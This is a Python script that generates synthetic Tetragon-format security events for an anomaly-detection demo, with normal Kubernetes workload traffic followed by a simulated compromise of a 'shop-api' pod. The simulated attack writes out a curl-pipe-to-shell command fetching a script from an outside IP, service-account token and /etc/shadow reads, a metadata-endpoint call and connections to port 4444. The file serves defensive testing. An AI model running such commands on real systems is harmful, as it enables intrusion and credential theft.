#!/usr/bin/env python3
"""Generate SYNTHETIC runtime events in Tetragon's JSON export format (one JSON object per line).

These are NOT captured from a live Tetragon agent (the dev sandbox kernel has no kprobe support; see docs/ENVIRONMENT.md).
They follow Tetragon's GetEventsResponse JSON schema so the real parser (backend/app/collectors/tetragon.py) is exercised
end to end. Every event carries "awbe_synthetic": true and the UI labels the data accordingly.

Timeline (relative to --anchor, default now): 72h of normal behaviour, then in the last ~3h:
  * shop-api: an injected shell, tool download, service-account token read, metadata + C2 connections
  * shop-frontend: a benign new dependency (analytics service) - demonstrates "accept as legitimate"
  * report-generator: clean
"""
from __future__ import annotations

import argparse
import base64
import json
import random
from datetime import datetime, timedelta, timezone

NODE = "demo-node-1"
rng = random.Random(1337)


def ts(dt: datetime) -> str:
    return dt.astimezone(timezone.utc).strftime("%Y-%m-%dT%H:%M:%S.%f") + "000Z"


def eid(*parts) -> str:
    return base64.b64encode(f"{NODE}:{'|'.join(map(str, parts))}".encode()).decode()


class Workload:
    def __init__(self, name, kind, image, labels, ns="shop"):
        self.name, self.kind, self.image, self.ns = name, kind, image, ns
        self.pod_suffix = f"{rng.randrange(16**9):09x}-{rng.choice('abcdefghjkmnpqrstuvwxyz')}{rng.randrange(10**3):03d}x"
        self.pod = f"{name}-{self.pod_suffix}"
        self.labels = {"app": name, **labels}

    def proc(self, binary, args, uid, when, parent, pid):
        return {"exec_id": eid(self.pod, binary, pid, when.isoformat()), "pid": pid, "uid": uid, "cwd": "/app", "binary": binary,
                "arguments": args, "flags": "execve clone", "start_time": ts(when), "auid": 4294967295, "tid": pid,
                "pod": {"namespace": self.ns, "name": self.pod,
                        "container": {"id": f"containerd://{rng.randrange(16**12):012x}", "name": self.name,
                                      "image": {"id": "sha256:" + "ab" * 16, "name": self.image}, "pid": pid % 100 + 1},
                        "pod_labels": self.labels, "workload": self.name, "workload_kind": self.kind},
                "parent_exec_id": eid(self.pod, parent, "parent")}


events: list[dict] = []
pid_counter = [1000]


def next_pid():
    pid_counter[0] += rng.randrange(1, 9)
    return pid_counter[0]


def exec_ev(w, when, binary, args="", uid=1000, parent="/usr/local/bin/gunicorn"):
    p = w.proc(binary, args, uid, when, parent, next_pid())
    par = w.proc(parent, "", uid, when - timedelta(minutes=5), "/pause", next_pid())
    events.append({"process_exec": {"process": p, "parent": par}, "node_name": NODE, "time": ts(when), "awbe_synthetic": True})


def file_ev(w, when, binary, path, op="read", uid=1000):
    p = w.proc(binary, "", uid, when - timedelta(minutes=30), "/pause", next_pid())
    mask = {"read": 4, "write": 2}[op]
    events.append({"process_kprobe": {"process": p, "parent": {}, "function_name": "security_file_permission",
                                      "args": [{"file_arg": {"path": path, "permission": "-rw-r--r--"}}, {"int_arg": mask}],
                                      "action": "KPROBE_ACTION_POST", "policy_name": "awbe-file-monitoring", "return_action": "KPROBE_ACTION_POST"},
                   "node_name": NODE, "time": ts(when), "awbe_synthetic": True})


def net_ev(w, when, binary, ip, port, uid=1000):
    p = w.proc(binary, "", uid, when - timedelta(minutes=30), "/pause", next_pid())
    events.append({"process_kprobe": {"process": p, "parent": {}, "function_name": "tcp_connect",
                                      "args": [{"sock_arg": {"family": "AF_INET", "type": "SOCK_STREAM", "protocol": "IPPROTO_TCP",
                                                             "saddr": "10.244.1.17", "daddr": ip, "sport": rng.randrange(32768, 60999),
                                                             "dport": port, "state": "TCP_SYN_SENT"}}],
                                      "action": "KPROBE_ACTION_POST", "policy_name": "awbe-network-monitoring", "return_action": "KPROBE_ACTION_POST"},
                   "node_name": NODE, "time": ts(when), "awbe_synthetic": True})


def jitter(sec=40):
    return timedelta(seconds=rng.uniform(0, sec))


def build(anchor: datetime) -> None:
    start = anchor - timedelta(hours=72)
    api = Workload("shop-api", "Deployment", "registry.example.com/shop/api:1.8.2", {"tier": "backend"})
    web = Workload("shop-frontend", "Deployment", "nginx:1.27-alpine", {"tier": "frontend"})
    rep = Workload("report-generator", "CronJob", "registry.example.com/shop/reports:0.9.4", {"tier": "batch"})
    PY, GU = "/usr/local/bin/python3.11", "/usr/local/bin/gunicorn"
    SP = "/usr/local/lib/python3.11/site-packages"

    # --- shop-api: steady-state
    t = start
    while t < anchor:
        # pod (re)start every 12h: gunicorn + imports
        if (t - start).total_seconds() % (12 * 3600) < 1:
            exec_ev(api, t, GU, "--bind 0.0.0.0:8000 app.main:app", parent="/pause")
            for i in range(40):
                file_ev(api, t + timedelta(seconds=i), PY, f"{SP}/pkg{i % 17}/mod{i}.py")
            file_ev(api, t, PY, "/app/config/settings.yaml")
        if int((t - start).total_seconds()) % 600 == 0:
            exec_ev(api, t + jitter(), PY, "/app/healthcheck.py", parent=GU)
            file_ev(api, t + jitter(), PY, "/app/config/settings.yaml")
            file_ev(api, t + jitter(), PY, f"/tmp/tmp{rng.randrange(16**8):08x}", "write")
            file_ev(api, t + jitter(), PY, "/var/log/shop/app.log", "write")
            file_ev(api, t + jitter(), PY, "/etc/ssl/certs/ca-certificates.crt")
        if int((t - start).total_seconds()) % 180 == 0:
            net_ev(api, t + jitter(), PY, "10.96.12.5", 5432)
            net_ev(api, t + jitter(), PY, "10.96.8.3", 6379)
        if int((t - start).total_seconds()) % 900 == 0:
            net_ev(api, t + jitter(), PY, "54.230.4.17", 443)
        t += timedelta(minutes=1)
        # keep loop cheap: advance to next multiple of 60s only

    # --- shop-frontend: steady-state
    t = start
    while t < anchor:
        s = int((t - start).total_seconds())
        if s % (12 * 3600) == 0:
            exec_ev(web, t, "/usr/sbin/nginx", "-g daemon off;", uid=0, parent="/pause")
            file_ev(web, t, "/usr/sbin/nginx", "/etc/nginx/nginx.conf", uid=0)
        if s % 120 == 0:
            net_ev(web, t + jitter(), "/usr/sbin/nginx", "10.96.30.4", 8000, uid=101)
            file_ev(web, t + jitter(), "/usr/sbin/nginx", f"/usr/share/nginx/html/asset{rng.randrange(12)}.js", uid=101)
            file_ev(web, t + jitter(), "/usr/sbin/nginx", "/var/log/nginx/access.log", "write", uid=101)
            file_ev(web, t + jitter(), "/usr/sbin/nginx", f"/var/cache/nginx/{rng.randrange(16**6):06x}", "write", uid=101)
        t += timedelta(minutes=1)

    # --- report-generator: every 6h (+ gzip once a day)
    t = start
    while t < anchor:
        run = int((t - start).total_seconds()) // (6 * 3600)
        for step in range(3):
            tt = t + timedelta(minutes=step * 2)
            exec_ev(rep, tt, "/usr/bin/pg_dump", f"-t table{step} shop", parent=PY, uid=1000)
            exec_ev(rep, tt + timedelta(seconds=30), PY, f"/app/build_report.py --part {step}", parent="/usr/bin/tini", uid=1000)
            file_ev(rep, tt + timedelta(seconds=40), PY, f"/reports/out-{run}-{step}.csv", "write")
        net_ev(rep, t, "/usr/bin/pg_dump", "10.96.12.5", 5432)
        net_ev(rep, t + timedelta(minutes=8), PY, "52.216.40.8", 443)
        if run % 4 == 0:
            exec_ev(rep, t + timedelta(minutes=9), "/usr/bin/gzip", "-9 /reports/summary.csv", parent=PY)
        file_ev(rep, t, PY, "/app/config/reports.yaml")
        for i in range(6):
            file_ev(rep, t + timedelta(seconds=i), PY, f"/reports/in-{i}.csv", "read")
        t += timedelta(hours=6)

    # --- ANOMALIES (last ~3h)
    a0 = anchor - timedelta(hours=3, minutes=10)
    exec_ev(api, a0, "/bin/sh", "-c curl -s http://185.220.101.45/x.sh | sh", uid=1000, parent=PY)
    exec_ev(api, a0 + timedelta(seconds=2), "/usr/bin/curl", "-s http://185.220.101.45/x.sh", uid=1000, parent="/bin/sh")
    net_ev(api, a0 + timedelta(seconds=2), "/usr/bin/curl", "185.220.101.45", 80)
    file_ev(api, a0 + timedelta(seconds=4), "/bin/sh", "/var/run/secrets/kubernetes.io/serviceaccount/token")
    file_ev(api, a0 + timedelta(seconds=5), "/bin/sh", "/var/run/secrets/kubernetes.io/serviceaccount/..2026_11_30_08_11_22.123/token")
    exec_ev(api, a0 + timedelta(seconds=6), "/usr/bin/id", "", uid=1000, parent="/bin/sh")
    net_ev(api, a0 + timedelta(seconds=8), "/usr/bin/curl", "169.254.169.254", 80)
    file_ev(api, a0 + timedelta(seconds=10), "/bin/sh", "/etc/shadow")
    net_ev(api, a0 + timedelta(seconds=12), "/bin/sh", "185.220.101.45", 4444)
    for k in range(4):
        net_ev(api, a0 + timedelta(seconds=30 + k * 60), "/bin/sh", "185.220.101.45", 4444)
    b0 = anchor - timedelta(hours=10)
    for k in range(60):  # benign: frontend starts calling a new analytics service
        net_ev(web, b0 + timedelta(minutes=k * 10), "/usr/sbin/nginx", "10.96.41.2", 9000, uid=101)
    events.sort(key=lambda e: e["time"])


def main() -> None:
    ap = argparse.ArgumentParser()
    ap.add_argument("--out", default="scripts/sample_data/tetragon-demo-events.ndjson")
    ap.add_argument("--anchor", help="ISO time; default: now (UTC, truncated to the minute)")
    a = ap.parse_args()
    anchor = datetime.fromisoformat(a.anchor) if a.anchor else datetime.now(timezone.utc).replace(second=0, microsecond=0)
    build(anchor)
    with open(a.out, "w") as fh:
        for e in events:
            fh.write(json.dumps(e, separators=(",", ":")) + "\n")
    print(f"wrote {len(events)} synthetic Tetragon-format events to {a.out} (anchor {anchor.isoformat()})")


if __name__ == "__main__":
    main()
